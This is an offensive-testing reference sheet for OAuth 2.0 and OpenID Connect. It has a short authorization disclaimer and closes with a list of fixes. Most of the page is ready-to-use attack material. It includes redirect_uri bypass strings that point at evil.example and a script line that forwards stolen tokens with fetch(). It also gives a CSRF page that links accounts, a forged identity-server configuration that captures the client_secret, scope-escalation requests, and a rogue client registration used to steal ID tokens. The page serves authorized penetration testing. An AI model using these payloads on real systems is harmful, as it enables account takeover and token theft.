---
title: OAuth and OpenID Connect — Reference
brand: OAuth <span>&amp; OIDC</span>
tagline: OAuth 2.0 and OpenID Connect reference · where the flow can be bent
sub: Three parties and a browser. Every arrow between them is a check somebody had to remember
---
A practical reference for testing **OAuth 2.0 and OpenID Connect** from the outside: the
client application, the identity server and what travels between them. Use only on systems
you are authorized to test.

# Workflow

```
1. Map it: /.well-known/openid-configuration, the "Sign in with..." link, the client's scripts.
2. For each client: which flow (response_type), which redirect_uri, is there state, is there PKCE.
3. redirect_uri: what does the server compare? Try it without an account, with prompt=none.
4. The callback: does it check state? Can a code or a token from elsewhere be fed to it?
5. Identity: what does the client use to decide who you are (sub, email, something the browser sends)?
6. Tokens: who were they made for (aud), what do they open (scope), can they be widened?
7. The server itself: registration, sign-up, consent, grants a client should not have.
```

# Who is who

| Piece | What it is |
|---|---|
| Client | The application that wants to sign somebody in or use an API for them |
| Identity server | Signs people in and hands out codes and tokens (authorization server, IdP) |
| `client_id` · `client_secret` | The application's name (public) and its password (never in a browser or a phone) |
| `redirect_uri` | Where the browser is sent back, with the code or the token |
| `state` | A random value tied to the browser that started: the answer has to bring it back |
| `code` | Short-lived, single use. The client exchanges it for tokens, with its secret |
| `access_token` | Opens the API. `id_token` (a JWT) says who signed in. `refresh_token` gets new ones |
| `scope` | What the token may do. `openid` asks for an identity |

```
browser  ->  GET /authorize?response_type=code&client_id=X&redirect_uri=R&scope=openid&state=S
browser  <-  302 R?code=C&state=S
client   ->  POST /token   grant_type=authorization_code&code=C&redirect_uri=R&client_secret=...
client   <-  {"access_token": ..., "id_token": ..., "refresh_token": ...}
```

| `response_type` | What comes back, and where | Usual weakness |
|---|---|---|
| `code` | a code, in the query | `redirect_uri`, `state`, PKCE |
| `token` | an access token, after the `#` | anything that forwards a visitor: the fragment travels with the redirect |
| `id_token` | a signed identity, after the `#` | who it was made for is rarely checked |

# Secrets and grants {#secrets}

```
# everything the server offers
curl -s https://id.example/.well-known/openid-configuration

# a client_secret found in a script, a repository or an .env makes you that application
curl -s https://id.example/token -d grant_type=client_credentials -d client_id=X -d client_secret=S -d scope=...

# the same with HTTP Basic
curl -s https://id.example/token -u 'X:S' -d grant_type=client_credentials

# passwords without a login page, if the grant is enabled
curl -s https://id.example/token -d grant_type=password -d client_id=X -d username=... -d password=...
```

Ask for every scope the server lists, one at a time. The application that leaked the secret
uses one; it is often allowed more.

# redirect_uri {#redirect-uri}

The whole flow rests on the code or the token going back to the client and nowhere else.
What matters is **how the server compares** the address it is given with the one registered.
It can be tested without an account: with `prompt=none` the server answers at once, with a
redirect if the address is accepted and an error page if it is not.

| The server accepts | So it compares | Try |
|---|---|---|
| anything | nothing | your own address |
| another path and another port, not another host | that it **starts with** `https://app.example` | `https://app.example@evil.example/` · `https://app.example.evil.example/` |
| a subdomain | that the host **ends with** `app.example` | `https://evilapp.example/` · a subdomain you can write to |
| your address if the right one is somewhere in it | that it **contains** it | `https://evil.example/?https://app.example/callback` |
| any path on the right host | the host, or a prefix with the slash | a page **on the client** that passes visitors on: an open redirect, an XSS, a page that loads your image |
| only the right one, but two are allowed | one, and uses the other | `&redirect_uri=RIGHT&redirect_uri=MINE`, in both orders |
| only the right one | all of it | nothing here: look at state, identity and audience |

```
# the victim only has to open this while signed in at the identity server
https://id.example/authorize?response_type=code&client_id=X&scope=openid&state=x&redirect_uri=https%3A%2F%2Fapp.example%40evil.example%2Fin

# tokens come back after the #, which no server sees: a page of yours passes it on
<script>if (location.hash) fetch('/caught?' + location.hash.slice(1))</script>

# an open redirect on the client keeps the fragment: the token follows the visitor
redirect_uri=https://app.example/out?to=https://evil.example/catch        (URL-encoded)
```

**Using a stolen code.** The client holds the secret, so let the client redeem it: start a
sign-in of your own to get a `state` that belongs to your browser, stop before the callback,
and open the callback with the victim's code and your state. If the server ties a code to
the `redirect_uri` it was issued for, this fails (`redirect_uri mismatch`), and the code has
to be issued with the right address: back to the last rows of the table. A **public** client
has no secret, so its codes can be redeemed by anybody; PKCE is what stops that.

# state {#state}

`state` ties the answer to the browser that asked. Without it, a callback is a link that
anybody can be sent to.

```
# does it check? each try uses up a code of yours
/callback?code=MINE&state=wrong        /callback?code=MINE&state=        /callback?code=MINE

# linking: start linking YOUR identity, stop at the redirect, and have the victim open it
curl -s -o /dev/null -w '%{redirect_url}' -b my-idp-cookies 'https://id.example/authorize?response_type=code&client_id=X&scope=openid&redirect_uri=https://app.example/link/callback'
<script>location = 'https://app.example/link/callback?code=MINE'</script>
```

The victim's account is now linked to your identity: sign in with it. Where there is no
linking, the same request signs the victim in to **your** account, and what they save there
is yours to read.

# Who are you, according to the client {#identity}

| The client decides by | Wrong when | Try |
|---|---|---|
| an email or user name **sent by the browser**, next to a token | the server only checks that the token is real | your token, their email |
| the `email` claim | the identity server does not verify addresses | create an account there with their address; look for `email_verified: false` |
| the `email` claim | the address can be changed at the identity server | change yours to theirs |
| `sub` | rarely | the right thing to use: go for the token or the code instead |

```
POST /authenticate   {"email": "admin@app.example", "token": "<my own valid token>"}
```

# Scopes {#scopes}

```
# ask for more at every step where a scope can be named
/authorize?...&scope=openid%20admin
POST /token   grant_type=authorization_code&code=C&scope=admin
POST /token   grant_type=refresh_token&refresh_token=R&scope=admin
POST /token   grant_type=client_credentials&client_id=X&client_secret=S&scope=admin
```

A refreshed token should never carry more than the person agreed to. `insufficient_scope`
from the API names the scope it wants.

# The client picks the identity server {#issuer}

"Sign in with your organisation", an `issuer` or `discovery_url` field, a setting an
administrator of one tenant can change: the client reads the configuration from an address
and believes what that server says.

```
/.well-known/openid-configuration     {"issuer": "https://evil.example", "authorization_endpoint": ".../authorize",
                                       "token_endpoint": ".../token", "userinfo_endpoint": ".../userinfo"}
/authorize                            a page that goes back to redirect_uri with any code and the state it was given
/token                                {"access_token": "anything", "token_type": "Bearer"}
/userinfo                             {"sub": "1", "email": "admin@app.example", "email_verified": true}
```

The `issuer` in the document has to be the address you gave, to the letter. Two things come
with it for free: the request is made by the client's **server** (SSRF: try internal
addresses), and the client sends its `client_secret` to your token endpoint.

# A token made for somebody else {#audience}

An ID token says who signed in (`sub`), who signed it (`iss`) and **which application it was
made for** (`aud`). A client that checks the signature and not `aud` accepts tokens made for
any other application of the same server, including one of yours.

```
# 1. an application of your own
curl -s https://id.example/register -H 'Content-Type: application/json' -d '{"client_name": "x", "redirect_uris": ["https://evil.example/catch"]}'

# 2. the victim signs in to it (no screen if signing in alone needs no consent)
https://id.example/authorize?response_type=id_token&client_id=MINE&scope=openid&nonce=n&redirect_uri=https%3A%2F%2Fevil.example%2Fcatch

# 3. their token, at the other client
POST /authenticate   {"id_token": "<the victim's, aud: MINE>"}
```

The same goes for access tokens sent to a client that asks the identity server "is this
token valid?" and not "was it issued to me?". Look at a token before using it:
`cut -d. -f2 | base64 --decode`.

# The code {#code}

| Check | Missing when |
|---|---|
| single use | the same code is accepted twice |
| tied to the client | a code issued to one `client_id` is redeemed by another |
| tied to `redirect_uri` | redeemed with another address than the one it was issued for |
| PKCE | a public client redeems without `code_verifier`, or accepts `code_challenge_method=plain` |
| short life | still good after ten minutes |

With PKCE in place and a `redirect_uri` you control, do not fight it: send the victim
**your** link, with your `code_challenge` and your `state`, and only change the address.

# Reporting and fixing

Report the account that was entered or the data that was read, with the link the victim had
to open and the checks that were missing.

- **Compare `redirect_uri` exactly**, as a whole string, against a list. No prefixes, no patterns, no open redirects on the callback's host.
- `state` on every flow, tied to the session, checked before anything else. PKCE for every client, public or not.
- Tie a code to its client and its `redirect_uri`, and let it be used once.
- The client decides who somebody is from `sub` and `iss`, read from a token it validated itself: signature, `iss`, **`aud`**, `exp`, `nonce`.
- Never trust `email` without `email_verified`, and never an identity the browser sends.
- A refreshed token gets the scopes of the grant or fewer.
- No secrets in browsers or phones: public clients, with PKCE. Give each client only the grants and scopes it uses.
- A fixed list of identity servers. If tenants bring their own, an identity from one tenant's server is only valid inside that tenant.
- Registration of clients behind a review, and consent for every client that is not yours.
